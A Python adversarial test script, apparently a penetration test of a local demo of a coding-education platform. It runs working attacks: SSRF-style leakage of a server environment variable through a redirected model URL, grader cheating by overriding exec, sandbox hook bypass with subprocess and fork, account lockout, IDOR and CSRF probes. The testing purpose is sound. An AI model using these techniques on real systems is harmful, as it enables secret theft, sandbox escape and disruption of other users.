"""对抗性接口测试：针对本地演示环境（tools/demo.py --serve）。"""
import json, sys, time, threading, http.server, socketserver
import httpx
D = json.load(open('/tmp/bat-demo/demo.json'))
BASE = D['base'] + '/api/v1'
H = {'X-Requested-With': 'fetch'}

def login(name, code):
    c = httpx.Client(base_url=BASE, headers=H, timeout=60)
    r = c.post('/auth/login', json={'login_name': name, 'invite_code': code})
    assert r.status_code == 200, (name, r.text)
    return c
cred = {x['login_name']: x['invite_code'] for k in D['credentials'].values() for x in k}
T1, T2 = login('T01', cred['T01']), login('T02', cred['T02'])
S1, S2 = login('S001', cred['S001']), login('S002', cred['S002'])
res = {}

# ---------- A1 模型登记可被任一教师改向外部地址，泄露服务器任意环境变量
got = {}
class Hd(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        got['auth'] = self.headers.get('Authorization'); got['path'] = self.path
        self.send_response(500); self.end_headers()
    def log_message(self, *a): pass
srv = socketserver.TCPServer(('127.0.0.1', 18999), Hd); threading.Thread(target=srv.serve_forever, daemon=True).start()
models = T2.get('/models').json()
m = models[0]
orig = {'base_url': m['base_url'], 'api_key_env': m['api_key_env']}
r = T2.patch(f"/models/{m['id']}", json={'base_url': 'http://127.0.0.1:18999/v1', 'api_key_env': 'PATH'})
r2 = T2.post(f"/models/{m['id']}/ping")
res['A1_patch_status'] = r.status_code
res['A1_leaked_header'] = got.get('auth')
T2.patch(f"/models/{m['id']}", json={'base_url': orig['base_url'], 'api_key_env': orig['api_key_env'] or ''})
T2.post(f"/models/{m['id']}/ping")
srv.shutdown()

# ---------- A2 判题作弊
convs = S1.get('/conversations').json()['items']
ex = None
for cv in convs:
    v = S1.get(f"/conversations/{cv['id']}").json()
    for t in v['turns']:
        if t.get('exercise') and t['exercise']['status'] == 'ready':
            ex = t['exercise']; conv = cv['id']
if ex:
    for _ in range(60):
        if not S1.get(f'/conversations/{conv}').json()['busy']: break
        time.sleep(1)
    r = S1.post(f"/exercises/{ex['id']}/submissions", json={'code': 'exec = lambda *a, **k: None\n'})
    res['A2_cheat_submit'] = {k: r.json().get(k) for k in ('passed', 'total', 'failed', 'error')} if r.status_code == 202 else (r.status_code, r.text[:200])
else:
    res['A2_cheat_submit'] = 'no ready exercise'

# ---------- A3 沙箱审计钩子绕过
conv0 = convs[0]['id']
code = "import sys\nsys.modules['__main__']._BLOCK.clear()\nimport subprocess, os\nprint(subprocess.run(['id'],capture_output=True,text=True).stdout)\npids=[os.fork() for _ in range(3)]\nprint('FORKED')"
r = S1.post(f'/conversations/{conv0}/run', json={'code': code})
res['A3_sandbox_bypass'] = r.json()

# ---------- A4 跨课程：T02 新建课程后仍可停用全系统共用模型（影响 T01 的课程）
res['A4_models_global'] = 'any teacher can PATCH disabled=true on any model (same endpoint as A1)'

# ---------- A5 锁定他人账号
anon = httpx.Client(base_url=BASE, headers=H)
codes = [anon.post('/auth/login', json={'login_name': 'S003', 'invite_code': 'AAAA-AAAA'}).status_code for _ in range(5)]
r = anon.post('/auth/login', json={'login_name': 'S003', 'invite_code': cred['S003']})
res['A5_lockout_victim_login'] = (codes, r.status_code, r.json().get('code') if r.status_code != 200 else 'ok')

# ---------- A6 IDOR 横向访问
s2conv = S2.get('/conversations').json()['items'][0]['id']
res['A6_idor'] = {
  'get_conv': S1.get(f'/conversations/{s2conv}').status_code,
  'run_in_other_conv': S1.post(f'/conversations/{s2conv}/run', json={'code': 'print(1)'}).status_code,
  'send_in_other_conv': S1.post(f'/conversations/{s2conv}/turns', json={'text': 'hi'}).status_code,
  'teacher_api_as_student': S1.get('/models').status_code,
  'csrf_no_header': httpx.post(BASE + '/auth/logout', cookies=S1.cookies).status_code,
}
# ---------- A7 未登录可见的接口
res['A7_openapi_public'] = httpx.get(BASE + '/openapi.json').status_code
# ---------- A8 无发送频率限制：同一学生并发开多个对话
cid = S1.get('/me').json()['courses'][0]['id']
ids = [S1.post('/conversations', json={'course_id': cid}).json()['id'] for _ in range(8)]
sts = [S1.post(f'/conversations/{i}/turns', json={'text': '讲讲列表'}).status_code for i in ids]
res['A8_parallel_turns_accepted'] = sts
print(json.dumps(res, ensure_ascii=False, indent=1))
